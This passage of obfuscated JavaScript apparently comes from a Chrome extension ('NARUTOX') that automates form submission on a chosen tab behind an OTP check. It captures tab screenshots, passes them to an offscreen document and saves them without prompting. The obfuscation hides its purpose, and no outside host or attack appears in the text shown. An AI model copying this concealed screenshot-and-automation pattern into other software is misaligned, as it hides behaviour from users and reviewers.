    const _0x489a26 = await _0x1b3553[_0x14a9c1(0x8f)](tryOpenPanelViaMessage, _0x3f2dbf['id']);
    if (_0x489a26 || await _0x1b3553[_0x14a9c1(0x2d9)](hasPanelOverlay, _0x3f2dbf['id']))
        return !![];
    await _0x1b3553[_0x14a9c1(0x2d9)](injectOpenPanelBridge, _0x3f2dbf['id']);
    const _0x3b06dd = await _0x1b3553[_0x14a9c1(0x24d)](tryOpenPanelViaMessage, _0x3f2dbf['id']);
    if (_0x3b06dd || await _0x1b3553[_0x14a9c1(0x75)](hasPanelOverlay, _0x3f2dbf['id']))
        return !![];
    return ![];
}
async function resolveAutomationTab(_0x319a34) {
    const _0x5786ba = _0x5a41ce, _0x3bcc37 = {
            'aHjPo': function (_0x326663, _0x1b4c35) {
                return _0x326663(_0x1b4c35);
            }
        };
    if (_0x319a34)
        try {
            const _0x46fe1f = await chrome[_0x5786ba(0x34b)][_0x5786ba(0x17f)](_0x319a34);
            if (_0x46fe1f && _0x46fe1f['id'] && !_0x3bcc37[_0x5786ba(0x33d)](isRestrictedTabUrl, _0x46fe1f[_0x5786ba(0x373)] || ''))
                return _0x46fe1f;
        } catch (_0x24ab92) {
        }
    try {
        const [_0x55df12] = await chrome[_0x5786ba(0x34b)][_0x5786ba(0x283)]({
            'active': !![],
            'lastFocusedWindow': !![]
        });
        if (_0x55df12 && _0x55df12['id'] && !_0x3bcc37[_0x5786ba(0x33d)](isRestrictedTabUrl, _0x55df12[_0x5786ba(0x373)] || ''))
            return _0x55df12;
    } catch (_0x4ef643) {
    }
    try {
        const _0x1e7c44 = await chrome[_0x5786ba(0x34b)][_0x5786ba(0x283)]({ 'lastFocusedWindow': !![] });
        if (_0x1e7c44 && _0x1e7c44[_0x5786ba(0x3c6)])
            for (const _0x4a382c of _0x1e7c44) {
                if (!_0x4a382c || !_0x4a382c['id'])
                    continue;
                if (_0x3bcc37[_0x5786ba(0x33d)](isRestrictedTabUrl, _0x4a382c[_0x5786ba(0x373)] || ''))
                    continue;
                return _0x4a382c;
            }
    } catch (_0x2764b7) {
    }
    return null;
}
async function toggleAutoSubmitOnTab(_0x262ef1) {
    const _0x162034 = _0x5a41ce, _0x1507b2 = {
            'lfsIk': function (_0x199e1a) {
                return _0x199e1a();
            },
            'cRbot': _0x162034(0x36b) + _0x162034(0x1ce) + _0x162034(0x1b7) + _0x162034(0xc6),
            'kPbga': function (_0x398ec7, _0x5bc795) {
                return _0x398ec7(_0x5bc795);
            },
            'aFOBA': _0x162034(0x33c) + _0x162034(0x2f2) + 'd',
            'bHZKh': _0x162034(0x326) + _0x162034(0xd0) + _0x162034(0x7a),
            'fBqhV': function (_0x51c731, _0x311848) {
                return _0x51c731 === _0x311848;
            },
            'OeNZc': _0x162034(0x167),
            'YOnEN': function (_0x3e5347, _0x2297df) {
                return _0x3e5347 !== _0x2297df;
            },
            'iUEOV': _0x162034(0x456) + _0x162034(0x269) + _0x162034(0x155),
            'lHTHv': _0x162034(0x35b) + _0x162034(0x254)
        };
    if (!await _0x1507b2[_0x162034(0x10b)](getOtpVerified))
        return {
            'ok': ![],
            'reason': _0x1507b2[_0x162034(0x429)]
        };
    const _0x368f0c = await _0x1507b2[_0x162034(0x2a8)](resolveAutomationTab, _0x262ef1);
    if (!_0x368f0c || !_0x368f0c['id'])
        return {
            'ok': ![],
            'reason': _0x1507b2[_0x162034(0x3cf)]
        };
    try {
        await chrome[_0x162034(0x381)][_0x162034(0x124)][_0x162034(0x3b4)]({ 'NARUTOX_panel_target_tab_id': _0x368f0c['id'] });
    } catch (_0x3a5106) {
    }
    await _0x1507b2[_0x162034(0x2a8)](ensureTopContentScript, _0x368f0c['id']);
    try {
        const _0x1d1660 = await chrome[_0x162034(0x34b)][_0x162034(0x23a) + 'e'](_0x368f0c['id'], { 'type': _0x1507b2[_0x162034(0x3b1)] }, { 'frameId': 0x0 });
        if (_0x1d1660 && _0x1507b2[_0x162034(0x28d)](typeof _0x1d1660[_0x162034(0x411)], _0x1507b2[_0x162034(0x3ff)]))
            return {
                'ok': _0x1507b2[_0x162034(0x2db)](_0x1d1660['ok'], ![]),
                'isRunning': !!_0x1d1660[_0x162034(0x411)],
                'reason': _0x1d1660[_0x162034(0x1e2)] || ''
            };
        return {
            'ok': ![],
            'reason': _0x1507b2[_0x162034(0xf3)]
        };
    } catch (_0x579a68) {
        return {
            'ok': ![],
            'reason': _0x579a68[_0x162034(0x437)] || _0x1507b2[_0x162034(0x40f)]
        };
    }
}
async function getAutoSubmitStateOnTab(_0x369843) {
    const _0x229460 = _0x5a41ce, _0x273ffc = {
            'gLvls': function (_0x47b9de) {
                return _0x47b9de();
            },
            'AgICz': _0x229460(0x36b) + _0x229460(0x1ce) + _0x229460(0x1b7) + _0x229460(0xc6),
            'Aknvt': function (_0x1b600c, _0x803911) {
                return _0x1b600c(_0x803911);
            },
            'jXGlJ': _0x229460(0x33c) + _0x229460(0x2f2) + 'd',
            'WOqjo': _0x229460(0x32e) + _0x229460(0x203) + _0x229460(0x11d),
            'yPJwt': function (_0x208947, _0x262c20) {
                return _0x208947 === _0x262c20;
            },
            'SOzlE': _0x229460(0x167),
            'NKcBU': function (_0x45d254, _0x56364d) {
                return _0x45d254 !== _0x56364d;
            },
            'qffdj': _0x229460(0x408) + _0x229460(0x41d) + _0x229460(0xd1) + _0x229460(0x2ea),
            'VNDZF': _0x229460(0x2be) + _0x229460(0x1c3)
        };
    if (!await _0x273ffc[_0x229460(0x2f4)](getOtpVerified))
        return {
            'ok': ![],
            'isRunning': ![],
            'reason': _0x273ffc[_0x229460(0x3b6)]
        };
    const _0x337c72 = await _0x273ffc[_0x229460(0x377)](resolveAutomationTab, _0x369843);
    if (!_0x337c72 || !_0x337c72['id'])
        return {
            'ok': ![],
            'isRunning': ![],
            'reason': _0x273ffc[_0x229460(0x9f)]
        };
    try {
        await chrome[_0x229460(0x381)][_0x229460(0x124)][_0x229460(0x3b4)]({ 'NARUTOX_panel_target_tab_id': _0x337c72['id'] });
    } catch (_0x2861e2) {
    }
    await _0x273ffc[_0x229460(0x377)](ensureTopContentScript, _0x337c72['id']);
    try {
        const _0x12887e = await chrome[_0x229460(0x34b)][_0x229460(0x23a) + 'e'](_0x337c72['id'], { 'type': _0x273ffc[_0x229460(0x1dc)] }, { 'frameId': 0x0 });
        if (_0x12887e && _0x273ffc[_0x229460(0x361)](typeof _0x12887e[_0x229460(0x411)], _0x273ffc[_0x229460(0x2bb)]))
            return {
                'ok': _0x273ffc[_0x229460(0x3f1)](_0x12887e['ok'], ![]),
                'isRunning': !!_0x12887e[_0x229460(0x411)],
                'reason': _0x12887e[_0x229460(0x1e2)] || ''
            };
        return {
            'ok': ![],
            'isRunning': ![],
            'reason': _0x273ffc[_0x229460(0x2f0)]
        };
    } catch (_0xe9b6ba) {
        return {
            'ok': ![],
            'isRunning': ![],
            'reason': _0xe9b6ba[_0x229460(0x437)] || _0x273ffc[_0x229460(0xb9)]
        };
    }
}
chrome[_0x5a41ce(0x3ba)][_0x5a41ce(0x22d)][_0x5a41ce(0x25e) + 'r'](_0x4255d5 => {
    const _0x480968 = _0x5a41ce, _0x20481a = {
            'dLclb': function (_0x5f27bd, _0x421148) {
                return _0x5f27bd(_0x421148);
            },
            'RNMrw': function (_0x5b263f, _0x40478a) {
                return _0x5b263f(_0x40478a);
            },
            'uIIWo': _0x480968(0x89),
            'Ypgqv': _0x480968(0x2fa),
            'Nllec': function (_0x5d6d97, _0x599b40) {
                return _0x5d6d97(_0x599b40);
            },
            'qpUdW': function (_0x2a2e74, _0x17c76f) {
                return _0x2a2e74 + _0x17c76f;
            },
            'StdKC': _0x480968(0x129) + '?',
            'ERIXV': _0x480968(0x129)
        }, _0x2bffc6 = new URLSearchParams();
    _0x4255d5 && _0x4255d5['id'] && !_0x20481a[_0x480968(0x84)](isRestrictedTabUrl, _0x4255d5[_0x480968(0x373)] || '') && (_0x2bffc6[_0x480968(0x3b4)](_0x20481a[_0x480968(0x3fa)], _0x20481a[_0x480968(0x459)](String, _0x4255d5['id'])), chrome[_0x480968(0x381)][_0x480968(0x124)][_0x480968(0x3b4)]({ 'NARUTOX_panel_target_tab_id': _0x4255d5['id'] })[_0x480968(0x3e2)](() => {
    }));
    _0x4255d5 && _0x4255d5[_0x480968(0x2fa)] && _0x2bffc6[_0x480968(0x3b4)](_0x20481a[_0x480968(0x297)], _0x20481a[_0x480968(0x321)](String, _0x4255d5[_0x480968(0x2fa)]));
    const _0x4ffdc3 = _0x2bffc6[_0x480968(0x74)](), _0x5db44c = chrome[_0x480968(0x2f1)][_0x480968(0xcd)](_0x4ffdc3 ? _0x20481a[_0x480968(0x225)](_0x20481a[_0x480968(0x434)], _0x4ffdc3) : _0x20481a[_0x480968(0x1d7)]);
    chrome[_0x480968(0x34b)][_0x480968(0x311)]({ 'url': _0x5db44c })[_0x480968(0x3e2)](() => {
        const _0xd43439 = _0x480968;
        _0x20481a[_0xd43439(0x459)](openPanelForTab, _0x4255d5)[_0xd43439(0x3e2)](() => {
        });
    });
}), chrome[_0x5a41ce(0x2f1)][_0x5a41ce(0x371)][_0x5a41ce(0x25e) + 'r'](_0x36ac39 => {
    const _0x3088f2 = _0x5a41ce, _0x106ccc = {
            'tJwQK': _0x3088f2(0x26a),
            'NgOiM': function (_0x408276, _0x297993) {
                return _0x408276(_0x297993);
            },
            'AMAAq': function (_0x310272) {
                return _0x310272();
            },
            'rFHVW': function (_0x873298, _0x48774f, _0x16fa6f) {
                return _0x873298(_0x48774f, _0x16fa6f);
            }
        };
    ports[_0x3088f2(0x151)](_0x36ac39), _0x106ccc[_0x3088f2(0x24e)](registerServiceWorker), _0x36ac39[_0x3088f2(0x438) + 'ct'][_0x3088f2(0x25e) + 'r'](() => {
        const _0x3d9b94 = _0x3088f2;
        ports[_0x3d9b94(0x14d)](_0x36ac39);
    });
    const _0x18765d = _0x106ccc[_0x3088f2(0x34d)](setInterval, () => {
        const _0x9fda91 = _0x3088f2;
        try {
            _0x36ac39[_0x9fda91(0x42d) + 'e']({ 'type': _0x106ccc[_0x9fda91(0xf5)] });
        } catch (_0x909e07) {
            _0x106ccc[_0x9fda91(0x388)](clearInterval, _0x18765d);
        }
    }, 0x293 * 0x16 + 0x84 * -0x108 + 0x1 * 0xb126);
});
let offscreenCreated = ![];
async function ensureOffscreenDocument() {
    const _0xce313b = _0x5a41ce, _0x56ef94 = {
            'dHAQf': _0xce313b(0x1b0) + _0xce313b(0x327),
            'LmRHq': function (_0x31e372, _0x2dfb9c) {
                return _0x31e372 > _0x2dfb9c;
            },
            'tQzan': _0xce313b(0x116) + _0xce313b(0x1a1),
            'HmlXF': _0xce313b(0x157) + _0xce313b(0xe0),
            'MCNYb': _0xce313b(0xf6) + _0xce313b(0x23d) + _0xce313b(0x26b) + 'n',
            'dEpSj': _0xce313b(0x2da) + _0xce313b(0x228)
        };
    if (offscreenCreated)
        return !![];
    try {
        const _0x5a61e1 = await chrome[_0xce313b(0x2f1)][_0xce313b(0x350) + 's']({ 'contextTypes': [_0x56ef94[_0xce313b(0xca)]] });
        if (_0x56ef94[_0xce313b(0xc4)](_0x5a61e1[_0xce313b(0x3c6)], 0xe8f + 0x1f79 + -0x2e08))
            return offscreenCreated = !![], !![];
        return await chrome[_0xce313b(0x187)][_0xce313b(0x36f) + _0xce313b(0x1cc)]({
            'url': _0x56ef94[_0xce313b(0xc9)],
            'reasons': [_0x56ef94[_0xce313b(0x12f)]],
            'justification': _0x56ef94[_0xce313b(0x25b)]
        }), offscreenCreated = !![], !![];
    } catch (_0x17da2c) {
        if (_0x17da2c[_0xce313b(0x437)]?.[_0xce313b(0x35f)](_0x56ef94[_0xce313b(0x2c6)]))
            return offscreenCreated = !![], !![];
        return ![];
    }
}
const capturedHits = new Map();
async function captureScreenshot(_0x300575, _0x45ca6c = {}) {
    const _0x52975e = _0x5a41ce, _0x170ff6 = {
            'rwlaY': function (_0x59eee3, _0x32fa5d) {
                return _0x59eee3 === _0x32fa5d;
            },
            'GozcK': function (_0x57274e, _0x18f432) {
                return _0x57274e === _0x18f432;
            },
            'RCxVs': _0x52975e(0x3ae),
            'niinf': _0x52975e(0x15a),
            'rUMZk': function (_0x104dd6, _0x342cd9) {
                return _0x104dd6(_0x342cd9);
            },
            'nqSTU': _0x52975e(0xa7) + _0x52975e(0x1d4) + 'ss',
            'hSGmY': function (_0x4701ab, _0x36163c) {
                return _0x4701ab || _0x36163c;
            },
            'cGYsv': _0x52975e(0x1ab),
            'bOcsA': function (_0x382154, _0x2bfdc2) {
                return _0x382154 < _0x2bfdc2;
            },
            'kfeLW': function (_0x231262, _0x509cfa) {
                return _0x231262 - _0x509cfa;
            },
            'wGyGW': function (_0x5bc802, _0x429d0c, _0x54263f) {
                return _0x5bc802(_0x429d0c, _0x54263f);
            },
            'pnYEY': _0x52975e(0x1ec) + _0x52975e(0x313) + 'w',
            'KAAvS': function (_0x4f1f72) {
                return _0x4f1f72();
            },
            'FriLo': _0x52975e(0x147) + _0x52975e(0x33e),
            'aCXSB': function (_0x4055e7, _0x588f09) {
                return _0x4055e7 + _0x588f09;
            },
            'VywEG': _0x52975e(0x232),
            'GqSLP': _0x52975e(0x30c)
        };
    try {
        const _0xfad111 = _0x170ff6[_0x52975e(0x339)](_0x45ca6c[_0x52975e(0x250)], !![]), _0x3a5ef8 = _0x170ff6[_0x52975e(0x339)](_0x45ca6c[_0x52975e(0x162)], !![]), _0x1555b = _0x170ff6[_0x52975e(0x339)](_0x45ca6c[_0x52975e(0x160) + _0x52975e(0x37d)], !![]), _0x342116 = _0x170ff6[_0x52975e(0x1de)](_0x45ca6c[_0x52975e(0x1a6) + _0x52975e(0x1bf)], !![]), _0x344122 = _0x170ff6[_0x52975e(0x339)](_0x45ca6c[_0x52975e(0x20f)], _0x170ff6[_0x52975e(0x37c)]) ? _0x170ff6[_0x52975e(0x37c)] : _0x170ff6[_0x52975e(0xc1)], _0xb02cef = Number[_0x52975e(0x220)](_0x45ca6c[_0x52975e(0x348)]) ? Math[_0x52975e(0x247)](-0x17 * 0x76 + -0x1c9 * 0x15 + -0x559 * -0x9, Math[_0x52975e(0x3a5)](-0x1f3 * 0xd + 0x52 * -0x23 + 0x31 * 0xc1, _0x170ff6[_0x52975e(0x9a)](Number, _0x45ca6c[_0x52975e(0x348)]))) : -0x10c8 + 0x2112 + -0xfe6;
        if (!_0xfad111) {
            let _0x530179 = await chrome[_0x52975e(0x381)][_0x52975e(0x124)][_0x52975e(0x17f)]([_0x170ff6[_0x52975e(0x25a)]]);
            if (_0x170ff6[_0x52975e(0x1de)](_0x530179[_0x52975e(0xa7) + _0x52975e(0x1d4) + 'ss'], ![]))
                return null;
        }
        const _0x31e320 = _0x170ff6[_0x52975e(0x1b2)](_0x300575, _0x170ff6[_0x52975e(0x1ac)]);
        if (!_0x342116) {
            let _0x25d237 = capturedHits[_0x52975e(0x17f)](_0x31e320), _0x364912 = Date[_0x52975e(0x22a)]();
            if (_0x25d237 && _0x170ff6[_0x52975e(0x91)](_0x170ff6[_0x52975e(0x24c)](_0x364912, _0x25d237), -0x1611 + -0x1a7e + -0x4417 * -0x1))
                return null;
        }
        capturedHits[_0x52975e(0x3b4)](_0x31e320, Date[_0x52975e(0x22a)]()), _0x170ff6[_0x52975e(0x16e)](setTimeout, () => capturedHits[_0x52975e(0x14d)](_0x31e320), -0x3c5 + 0x1 * 0x4633 + -0x1b5e), await new Promise(_0x2c7bfe => setTimeout(_0x2c7bfe, 0xac + 0x1 * 0x1271 + -0x1129 * 0x1));
        let _0x170d0c;
        if (_0x300575)
            _0x170d0c = await chrome[_0x52975e(0x34b)][_0x52975e(0x17f)](_0x300575);
        else {
            const [_0x2d374f] = await chrome[_0x52975e(0x34b)][_0x52975e(0x283)]({
                'active': !![],
                'currentWindow': !![]
            });
            _0x170d0c = _0x2d374f;
        }
        if (!_0x170d0c || !_0x170d0c[_0x52975e(0x2fa)])
            throw new Error(_0x170ff6[_0x52975e(0x29b)]);
        await chrome[_0x52975e(0x180)][_0x52975e(0x39e)](_0x170d0c[_0x52975e(0x2fa)], { 'focused': !![] }), await chrome[_0x52975e(0x34b)][_0x52975e(0x39e)](_0x170d0c['id'], { 'active': !![] }), await new Promise(_0x166423 => setTimeout(_0x166423, 0x3c2 * -0x6 + -0x41 * 0x19 + 0x31 * 0x99));
        let _0x4fca76 = await chrome[_0x52975e(0x34b)][_0x52975e(0x433) + _0x52975e(0x32c)](_0x170d0c[_0x52975e(0x2fa)], {
            'format': _0x344122,
            'quality': _0xb02cef
        });
        if (!_0x4fca76)
            return null;
        !_0x1555b && (await _0x170ff6[_0x52975e(0x445)](ensureOffscreenDocument), await chrome[_0x52975e(0x2f1)][_0x52975e(0x23a) + 'e']({
            'type': _0x170ff6[_0x52975e(0x1b8)],
            'dataUrl': _0x4fca76
        })[_0x52975e(0x3e2)](() => {
        }));
        if (!_0x3a5ef8) {
            let _0x55d25f = new Date()[_0x52975e(0x281) + 'g']()[_0x52975e(0x424)](/[:.]/g, '-');
            await chrome[_0x52975e(0x25f)][_0x52975e(0x1ed)]({
                'url': _0x4fca76,
                'filename': _0x170ff6[_0x52975e(0x2ff)](_0x170ff6[_0x52975e(0x2ff)](_0x170ff6[_0x52975e(0x15f)], _0x55d25f), _0x170ff6[_0x52975e(0x1fd)]),
                'saveAs': ![]
            });
        }
        return _0x4fca76;
    } catch (_0x5720e3) {
        return null;
    }
}
chrome[_0x5a41ce(0x2f1)][_0x5a41ce(0x32a)][_0x5a41ce(0x25e) + 'r']((_0x5e945d, _0x1044ad, _0x3140ba) => {
    const _0x2d0f52 = _0x5a41ce, _0x15b6e6 = {
            'qaYOB': function (_0x13b1ec, _0x2d3f78) {
                return _0x13b1ec(_0x2d3f78);
            },
            'HeRzn': function (_0x55bce0, _0x4412be) {
                return _0x55bce0(_0x4412be);
            },
            'PntFa': _0x2d0f52(0x280) + 'or',
            'vxkUG': _0x2d0f52(0x29c) + 'r',
            'ULIah': function (_0x50cba7, _0x4ba522) {
                return _0x50cba7(_0x4ba522);
            },
            'DFJvu': _0x2d0f52(0x430) + _0x2d0f52(0x126),
            'CATMG': function (_0x3b022a, _0xe1150e) {
                return _0x3b022a(_0xe1150e);
            },
            'VghXD': _0x2d0f52(0x1ba) + _0x2d0f52(0x2ef),
            'hgruJ': function (_0x48bf69, _0x3bd600) {
                return _0x48bf69(_0x3bd600);
            },
            'CbvIy': function (_0x5593c8) {
                return _0x5593c8();
            },
            'ptPKg': _0x2d0f52(0x7d) + _0x2d0f52(0x255) + _0x2d0f52(0x254),
            'KgmjA': function (_0x28805e, _0x1d547a) {
                return _0x28805e(_0x1d547a);
            },
            'AYpiq': function (_0x4b76c1) {
                return _0x4b76c1();
            },
            'CgnIN': function (_0x51e9ec, _0x4bc5ca) {
                return _0x51e9ec(_0x4bc5ca);
            },
            'UGIuQ': _0x2d0f52(0x27c) + _0x2d0f52(0x1a4),
            'IOANN': _0x2d0f52(0x1f1) + _0x2d0f52(0x8b),
            'trXcT': function (_0x4cc0d8, _0x26d2e8) {
                return _0x4cc0d8(_0x26d2e8);
            },
            'vVaHW': _0x2d0f52(0x412) + 'd',
            'KhspT': function (_0x39ea5b, _0xddb6c6) {
                return _0x39ea5b < _0xddb6c6;
            },
            'TjffA': _0x2d0f52(0x3ad) + _0x2d0f52(0x333) + _0x2d0f52(0x118),
            'euMKU': _0x2d0f52(0x3a1) + _0x2d0f52(0x1f3) + _0x2d0f52(0x237),
            'vyQre': function (_0x52c5a3, _0x577c2f, _0x323663) {
                return _0x52c5a3(_0x577c2f, _0x323663);
            },
            'XPsSn': _0x2d0f52(0x3ae),
            'HqnNi': function (_0x427160, _0xa19298, _0x44c5ad, _0x49b726) {
                return _0x427160(_0xa19298, _0x44c5ad, _0x49b726);
            },
            'uCMYT': _0x2d0f52(0x2f3) + _0x2d0f52(0x27e) + _0x2d0f52(0x2a1) + _0x2d0f52(0x19a),
            'XeFPa': _0x2d0f52(0x2fe),
            'xnPgh': _0x2d0f52(0x405) + _0x2d0f52(0x32f) + _0x2d0f52(0x290),
            'BUHON': function (_0x36edac, _0x24832b) {
                return _0x36edac || _0x24832b;
            },
            'Ulsix': _0x2d0f52(0x2a4) + _0x2d0f52(0x186) + 't',
            'wDAtM': function (_0x388f3d, _0xb3c8bb, _0x6b546d, _0x5ba395) {
                return _0x388f3d(_0xb3c8bb, _0x6b546d, _0x5ba395);
            },
            'tAtuG': _0x2d0f52(0x2a4) + _0x2d0f52(0x359) + _0x2d0f52(0x322),
            'UePZX': _0x2d0f52(0x10d) + _0x2d0f52(0x44f) + _0x2d0f52(0xd2) + _0x2d0f52(0x337),
            'oYdck': function (_0x59b3cd, _0x228ba1, _0x513034) {
                return _0x59b3cd(_0x228ba1, _0x513034);
            },
            'TlEop': _0x2d0f52(0x21e),
            'JExfJ': _0x2d0f52(0x2a4) + _0x2d0f52(0x186) + _0x2d0f52(0x2d7),
            'UEkcb': function (_0x53686d, _0xbdf12b) {
                return _0x53686d(_0xbdf12b);
            },
            'GBlQP': function (_0x1ed400, _0x5d570f) {
                return _0x1ed400 === _0x5d570f;
            },
            'PtWxV': _0x2d0f52(0x96),
            'gDnmg': function (_0x29ee2d, _0x89bbc8) {
                return _0x29ee2d === _0x89bbc8;
            },
            'DeLFz': _0x2d0f52(0x42b) + _0x2d0f52(0x103),
            'AEofS': _0x2d0f52(0x42b) + _0x2d0f52(0x20e) + _0x2d0f52(0x275),
            'xAlSh': _0x2d0f52(0x42b) + _0x2d0f52(0x7e),
            'LKaqx': _0x2d0f52(0x38e) + _0x2d0f52(0x44e),
            'QkCZN': _0x2d0f52(0x2b8) + _0x2d0f52(0x24f),
            'wlPHq': _0x2d0f52(0xe1) + _0x2d0f52(0x2bd) + _0x2d0f52(0x3ca) + _0x2d0f52(0x31d) + _0x2d0f52(0x449),
            'khMbS': function (_0x55172c, _0x172b65) {
                return _0x55172c(_0x172b65);
            },
            'OttDH': _0x2d0f52(0x267) + _0x2d0f52(0x23b) + _0x2d0f52(0x368),
            'jNBaN': function (_0x3e44c4, _0x5c31b7) {
                return _0x3e44c4(_0x5c31b7);
            },
            'BBqFs': function (_0x4e58e1, _0x46c7b9) {
                return _0x4e58e1 + _0x46c7b9;
            },
            'eNLUS': _0x2d0f52(0x3e7) + _0x2d0f52(0x260) + 'e>',
            'DxOXs': _0x2d0f52(0x3fd),
            'gplqF': function (_0x4582e4, _0x4aa45a) {
                return _0x4582e4 + _0x4aa45a;
            },
            'IHDGu': _0x2d0f52(0x3e7) + _0x2d0f52(0x40e) + _0x2d0f52(0x1c0),
            'ybiNu': function (_0x3ea97f, _0x101ffc) {
                return _0x3ea97f(_0x101ffc);
            },
            'bJjwI': function (_0x229ed2, _0x42424e) {
                return _0x229ed2 + _0x42424e;
            },
            'OXbfm': function (_0x233291, _0x5d52ef) {
                return _0x233291 !== _0x5d52ef;
            },
            'rxzdq': function (_0x24d128, _0x331593) {
                return _0x24d128 === _0x331593;
            },
            'NVqAh': _0x2d0f52(0x19f),
            'jwvae': function (_0x444508, _0x4d0d9d) {
                return _0x444508 && _0x4d0d9d;
            },
            'zrhOw': function (_0x346d0c, _0x4c4506, _0xec12f1) {
                return _0x346d0c(_0x4c4506, _0xec12f1);
            },
            'SItVF': _0x2d0f52(0x418) + _0x2d0f52(0x166) + _0x2d0f52(0x83),
            'nYSIu': function (_0x1c5359, _0x515acc) {
                return _0x1c5359(_0x515acc);
            },
            'kocBn': _0x2d0f52(0x365) + _0x2d0f52(0x31f) + _0x2d0f52(0x83),
            'QqkKA': _0x2d0f52(0x437),
            'rZtOl': _0x2d0f52(0x443) + 'd',
            'bjFjj': function (_0x71793c, _0x4d2f1f) {
                return _0x71793c === _0x4d2f1f;
            },
            'sdeGk': _0x2d0f52(0x13f) + _0x2d0f52(0x137) + _0x2d0f52(0x295),
            'GcIaf': function (_0x37b26d, _0xc11f96) {
                return _0x37b26d === _0xc11f96;
            },
            'cbjXn': function (_0xad36a6, _0x2f6e76) {
                return _0xad36a6 === _0x2f6e76;
            },
            'BtzsB': function (_0x18731, _0x4e4e99, _0x5743c3, _0xd1c01f) {
                return _0x18731(_0x4e4e99, _0x5743c3, _0xd1c01f);
            },
            'uDrtN': _0x2d0f52(0xe7) + _0x2d0f52(0x357),
            'JCeyt': function (_0x3e108c, _0x151615, _0x1e2aeb, _0x5b6cb0) {
                return _0x3e108c(_0x151615, _0x1e2aeb, _0x5b6cb0);
            },
            'EGodQ': _0x2d0f52(0x1af),
            'npJJJ': _0x2d0f52(0x274) + _0x2d0f52(0x126),
            'bdYNh': function (_0x57366d, _0x2c4195) {
                return _0x57366d === _0x2c4195;
            },
            'MgttN': _0x2d0f52(0x33b) + _0x2d0f52(0x346) + _0x2d0f52(0x126),
            'xluKQ': function (_0x46f526, _0x37e552) {
                return _0x46f526 || _0x37e552;
            },
            'AYIrI': _0x2d0f52(0x3c2) + _0x2d0f52(0x31a),
            'lTKjj': function (_0x3d828a, _0x58210d, _0xfb9fa9) {
                return _0x3d828a(_0x58210d, _0xfb9fa9);
            },
            'OQlvW': _0x2d0f52(0x3c9) + 'ed',
            'RDGnc': _0x2d0f52(0x30f) + _0x2d0f52(0x19c) + _0x2d0f52(0x293),
            'ZGdkT': function (_0x104fa5, _0x59b414) {
                return _0x104fa5 > _0x59b414;
            },
            'eLxSN': function (_0x5188e0) {
                return _0x5188e0();
            },
            'EMGtt': function (_0x364b08, _0x18acd5) {
                return _0x364b08(_0x18acd5);
            },
            'ebWcO': _0x2d0f52(0x12a) + _0x2d0f52(0x43f) + _0x2d0f52(0xb4),
            'qIlUZ': function (_0x525454, _0x28516e) {
                return _0x525454 * _0x28516e;
            },
            'rNrfr': function (_0x239e45) {
                return _0x239e45();
            },
            'UrGJX': _0x2d0f52(0x32d) + _0x2d0f52(0xb3),
            'vRezg': function (_0x29ab90, _0x5f2841) {
                return _0x29ab90(_0x5f2841);
            },
            'RMYou': _0x2d0f52(0x35d) + _0x2d0f52(0x290),
            'yggqP': function (_0x2562a9, _0x58b883) {
                return _0x2562a9(_0x58b883);
            },
            'ihmPu': function (_0x20c976) {
                return _0x20c976();
            },
            'WHUdl': function (_0x4e5ba6, _0x33c2ab) {
                return _0x4e5ba6(_0x33c2ab);
            },
            'pjzGO': _0x2d0f52(0x10a) + _0x2d0f52(0x81),
            'ZTRZP': function (_0x519de3, _0x590f36) {
                return _0x519de3(_0x590f36);
            },
            'WyvUY': _0x2d0f52(0x14f) + _0x2d0f52(0x195) + _0x2d0f52(0x404) + 'e.',
            'bkzRo': function (_0x37291c, _0x118867) {
                return _0x37291c(_0x118867);
            },
            'biOUw': _0x2d0f52(0x17c) + _0x2d0f52(0x39c),
            'iYoVX': function (_0x12407c, _0x2a4638) {
                return _0x12407c(_0x2a4638);
            },
            'gjarh': function (_0x29d129, _0xd2d31e) {
                return _0x29d129(_0xd2d31e);
            },
            'TieHb': _0x2d0f52(0xcf) + _0x2d0f52(0x126),
            'RUAjn': function (_0x53774d, _0x30637a) {
                return _0x53774d(_0x30637a);
            },
            'OVOPE': function (_0x27d9e2, _0x4ddda6) {
                return _0x27d9e2(_0x4ddda6);
            },
            'UwqTC': _0x2d0f52(0x233) + _0x2d0f52(0x27a),
            'ppRom': _0x2d0f52(0x82) + _0x2d0f52(0x2f6),
            'kLaRD': _0x2d0f52(0x253) + _0x2d0f52(0x2f6),
            'HOfqH': _0x2d0f52(0x264) + _0x2d0f52(0xf1) + 'C',
            'YcgTe': function (_0x19b1ff) {
                return _0x19b1ff();
            },
            'UeyoZ': _0x2d0f52(0x1ee) + _0x2d0f52(0xf1) + 'C',
            'NUorj': function (_0x375cc3, _0xe591bf) {
                return _0x375cc3(_0xe591bf);
            },
            'ZesZx': _0x2d0f52(0x2a9) + _0x2d0f52(0x442) + _0x2d0f52(0x2bf),
            'aZxzH': function (_0x1eaabc, _0x3f72d9) {
                return _0x1eaabc === _0x3f72d9;
            },
            'xWqmd': _0x2d0f52(0x32e) + _0x2d0f52(0x203) + _0x2d0f52(0x11d),
            'VOOgB': function (_0x4f47ca, _0x46d569) {
                return _0x4f47ca === _0x46d569;
            },
            'esLvG': _0x2d0f52(0x386) + _0x2d0f52(0x1d1),
            'euKUl': function (_0x21b96c, _0x3fa575) {
                return _0x21b96c === _0x3fa575;
            },
            'Ocyfy': _0x2d0f52(0x386) + _0x2d0f52(0x21f) + 'T',
            'bmvQF': function (_0x58a097, _0x3a0f26) {
                return _0x58a097 === _0x3a0f26;
            },
            'ZvsDU': _0x2d0f52(0x386) + _0x2d0f52(0x112) + _0x2d0f52(0x24a),
            'isxjb': function (_0x483dc3, _0x1d1f73) {
                return _0x483dc3 === _0x1d1f73;
            },
            'IirbM': _0x2d0f52(0x386) + _0x2d0f52(0x125),
            'grqbh': function (_0x5775c4, _0x33c3fa) {
                return _0x5775c4 === _0x33c3fa;
            },
            'JLrKg': _0x2d0f52(0x382) + _0x2d0f52(0x244) + _0x2d0f52(0x38c),
            'HTfvG': _0x2d0f52(0xee) + _0x2d0f52(0x3ac) + _0x2d0f52(0x2a2),
            'boRgn': _0x2d0f52(0xba) + _0x2d0f52(0x272),
            'QhVGf': _0x2d0f52(0x1f6) + _0x2d0f52(0xbe),
            'pnsai': _0x2d0f52(0x1f6) + _0x2d0f52(0x182),
            'adCsG': _0x2d0f52(0x1f6) + _0x2d0f52(0x95),
            'VXUsE': function (_0x3d904c, _0x17eae0) {
                return _0x3d904c === _0x17eae0;
            },
            'iYhNi': _0x2d0f52(0x1f6) + _0x2d0f52(0x173),
            'ljZrx': function (_0x4eaa88, _0x24ff08) {
                return _0x4eaa88 === _0x24ff08;
            },
